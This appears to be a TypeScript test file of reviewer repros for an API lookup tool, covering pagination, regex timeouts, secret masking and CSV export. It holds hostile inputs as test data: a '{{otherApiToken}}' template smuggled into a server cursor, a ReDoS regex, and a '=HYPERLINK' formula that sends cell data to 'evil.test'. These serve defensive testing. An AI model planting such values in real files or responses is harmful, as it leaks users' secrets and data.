// Reviewer repros for package A (feat/tools-any-response at 28972f4). Each test states the behavior a user should get;
// a failing test is a finding. See the review report for severity and suggested fixes.
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { SendFn } from "../batch";
import { parseRecords } from "../csv";
import { newRequest } from "../defaults";
import { bytesToBase64, lossyText } from "../responseBody";
import { readPath } from "../testing/jsonPath";
import { ThreadWorker } from "../testing/regexTestHelper";
import { inlineScriptRunner } from "../testing/scriptTestHelper";
import type { PreparedRequest, RequestDef, ResponseResult, SendOutcome } from "../types";
import { readCallField, runLookup, type LookupContext } from "./engine";
import { redactRunForStorage } from "../redactStorage";
import { restoreBodies, trimLookup } from "./lookupStore";
import { searchPattern } from "./patternSearch";
import { responseText } from "./responseValue";
import { tableText, initialTableState } from "./tableState";
import { cleanTools, newCall, newTool } from "./tools";
import { toolsVersionNeeded } from "./toolsFile";
import { applyTransforms } from "./transforms";
import type { LookupRecord, Paginate, Tool, ToolCall } from "./types";

/** What a saved lookup holds. */
const lookupForStorage = (record: LookupRecord, secrets?: readonly string[]) => redactRunForStorage(trimLookup(record), secrets);

const SECRET = "sk-live-0123456789abcdef";

function server(reply: (req: PreparedRequest, n: number) => unknown) {
  const sent: PreparedRequest[] = [];
  const send: SendFn = async (req) => {
    sent.push(req);
    const body = JSON.stringify(reply(req, sent.length));
    return { request: req, sentAt: new Date().toISOString(), ok: true, response: { status: 200, statusText: "", headers: [], body, sizeBytes: body.length, durationMs: 1 } } satisfies SendOutcome;
  };
  return { send, sent };
}

const def: RequestDef = { ...newRequest(), id: "r1", name: "Things", url: "https://api.test/things" };
const ctx = (send: SendFn): LookupContext => ({ findRequest: (id) => (id === "r1" ? def : null), envVars: { otherApiToken: SECRET }, send, scripts: inlineScriptRunner });
const toolWith = (paginate: Paginate): Tool => ({ ...newTool("T"), calls: [{ ...newCall("r1", "Things"), id: "a", paginate } as ToolCall] });

describe("R1 pagination: a value from the server is data, never a template", () => {
  it("a cursor holding {{name}} is sent as written, not filled from the environment", async () => {
    const s = server((_req, n) => (n === 1 ? { data: [{ id: 1 }], next: "{{otherApiToken}}" } : { data: [], next: null }));
    await runLookup(toolWith({ kind: "cursor", cursorPath: "$.next", param: "cursor", itemsPath: "$.data" }), {}, ctx(s.send));
    expect(s.sent).toHaveLength(2);
    expect(s.sent[1].url).not.toContain(SECRET);
  });

  it("a next link holding {{name}} in its query is sent as written, not filled from the environment", async () => {
    const s = server((_req, n) => (n === 1 ? { data: [{ id: 1 }], next: "/things?page=2&x={{otherApiToken}}" } : { data: [] }));
    await runLookup(toolWith({ kind: "next-link", path: "$.next", itemsPath: "$.data" }), {}, ctx(s.send));
    expect(s.sent).toHaveLength(2);
    expect(s.sent[1].url).not.toContain(SECRET);
  });
});

describe("R2 Text block pattern: a user's regular expression cannot freeze the app", () => {
  // At 28972f4 the match ran on the main thread: a 36-character line took 287 ms in plain Node, a 44-character one 4.7 s
  // (62 s under Vitest), and each extra word multiplied that by about 16. Now it runs in a worker and is stopped at the limit.
  beforeEach(() => vi.stubGlobal("Worker", ThreadWorker));
  afterEach(() => vi.unstubAllGlobals());

  it("a line-of-words pattern on one short line never holds the main thread, and is stopped with a reason", async () => {
    const response: ResponseResult = { status: 200, statusText: "OK", headers: [["content-type", "text/plain"]], body: "status: ok\nOrder 12345 shipped to the customer today for sure!\n", sizeBytes: 64, durationMs: 1 };
    let last = performance.now();
    let longestStall = 0;
    const beat = setInterval(() => {
      const now = performance.now();
      longestStall = Math.max(longestStall, now - last);
      last = now;
    }, 10);
    const shown = await responseText({ state: "done", status: 200, response }, "^(\\w+\\s?)+$", searchPattern);
    clearInterval(beat);
    expect(shown).toEqual({ ok: false, reason: { kind: "pattern-stopped", why: "timeout" } });
    expect(longestStall).toBeLessThan(250);
  }, 10_000);
});

describe("R3 transforms: min and max on a long list", () => {
  it("a group step's min over 200,000 items gives a number instead of throwing", () => {
    const items = Array.from({ length: 200_000 }, (_, i) => ({ v: i }));
    const run = () => applyTransforms(items, [{ kind: "group", by: "", aggregates: [{ name: "lo", fn: "min", path: "v" }] }]);
    expect(run).not.toThrow();
  });
});

describe("R4 lookup history: secrets are masked in bodies kept as bytes too", () => {
  it("a Latin-1 body that echoes a secret is not stored with the secret readable", () => {
    const bytes = new Uint8Array([...new TextEncoder().encode(`token=${SECRET}; caf`), 0xe9]);
    const response: ResponseResult = { status: 200, statusText: "OK", headers: [["content-type", "text/plain; charset=iso-8859-1"]], body: lossyText(bytes), bodyBase64: bytesToBase64(bytes), sizeBytes: bytes.length, durationMs: 1 };
    const rec: LookupRecord = { id: "l1", toolId: "t1", toolName: "T", startedAt: "2026-12-14T00:00:00.000Z", inputs: {}, stopped: false, results: [{ callId: "a", name: "A", state: "done", status: 200, response }] };
    const stored = lookupForStorage(rec, [SECRET]);
    expect(JSON.stringify(stored)).not.toContain(SECRET);
    const shownAgain = restoreBodies(stored).results[0].response!.body;
    expect(shownAgain).not.toContain(SECRET);
  });
});

describe("R5 paths: a JSON key that starts with @ (JSON-LD) still reads as before", () => {
  it("a field path @id reads the body's @id, as it did on main", () => {
    const call = { ...newCall("r1", "Person"), id: "a" };
    const body = JSON.stringify({ "@id": "https://example.org/people/7", "@type": "Person", name: "Ada" });
    const result = { callId: "a", name: "Person", state: "done" as const, status: 200, response: { status: 200, statusText: "OK", headers: [], body, sizeBytes: body.length, durationMs: 1 } };
    // main's readCallField was readPath(json, path):
    expect(readPath(JSON.parse(body), "@id")).toBe("https://example.org/people/7");
    expect(readCallField(call, result, "@id")).toBe("https://example.org/people/7");
  });
});

describe("R6 tools file version: @ paths need the version that reads them", () => {
  it("a tool whose only new feature is an @status field is not saved as a version an older app misreads", () => {
    const tool: Tool = { ...newTool("T"), calls: [{ ...newCall("r1", "Things"), id: "a" }], blocks: [{ id: "b", type: "fields", title: "", callId: "a", fields: [{ path: "@status", label: "Status", format: "text" }], row: 0 }] };
    // An app from before A1 reads "@status" as a JSON key: nothing, shown as a blank.
    expect(readPath({ ok: true }, "@status")).toBeUndefined();
    expect(toolsVersionNeeded([tool])).toBeGreaterThan(1);
  });
});

describe("R7 Copy as CSV/TSV: formula-like cells are guarded like saved reports", () => {
  it("a cell starting with = is copied with the report guard (a leading ')", () => {
    const text = tableText({ columns: ["name"], rows: [['=HYPERLINK("http://evil.test/?"&A1,"open")']], sortKeys: [[null]] }, initialTableState(), "\t");
    // The cell holds quotes, so the file quotes it: read the cell back, as a spreadsheet does.
    expect(parseRecords(text, "\t")[1][0].startsWith("'=")).toBe(true);
  });
});

describe("cleared: cleanTools drops junk in the new fields without throwing", () => {
  const junk: unknown[] = [null, undefined, 0, -1, 1.5, NaN, Infinity, "", "x", "[*]", "$..a", true, [], [null], {}, { __proto__: null }, { kind: "where" }, { kind: "group", by: 1 }];
  it("survives every junk value in transforms, paginate, pattern and hidden", () => {
    for (const j of junk) {
      const raw = [
        {
          id: "t",
          name: "T",
          inputs: [],
          calls: [
            { id: "a", name: "A", requestId: "r", mappings: [], paginate: j, lists: [{ id: "l", name: "L", path: "$.x", labelPath: "", choose: { kind: "none" }, transforms: [j, { kind: "compute", name: "n", expr: j }, { kind: "sort", path: j, dir: "asc" }, { kind: "group", by: "", aggregates: [j] }, { kind: "limit", count: j }] }] },
            { id: "b", name: "B", requestId: "r", mappings: [], paginate: { kind: "cursor", cursorPath: j, param: j, itemsPath: j, maxPages: j } },
          ],
          blocks: [
            { id: "x", type: "text", pattern: j, fields: [{ path: "a", hidden: j }] },
            { id: "y", type: "table", fields: [{ path: j, label: j, hidden: j }] },
          ],
        },
      ];
      expect(() => cleanTools(raw)).not.toThrow();
    }
  });
});
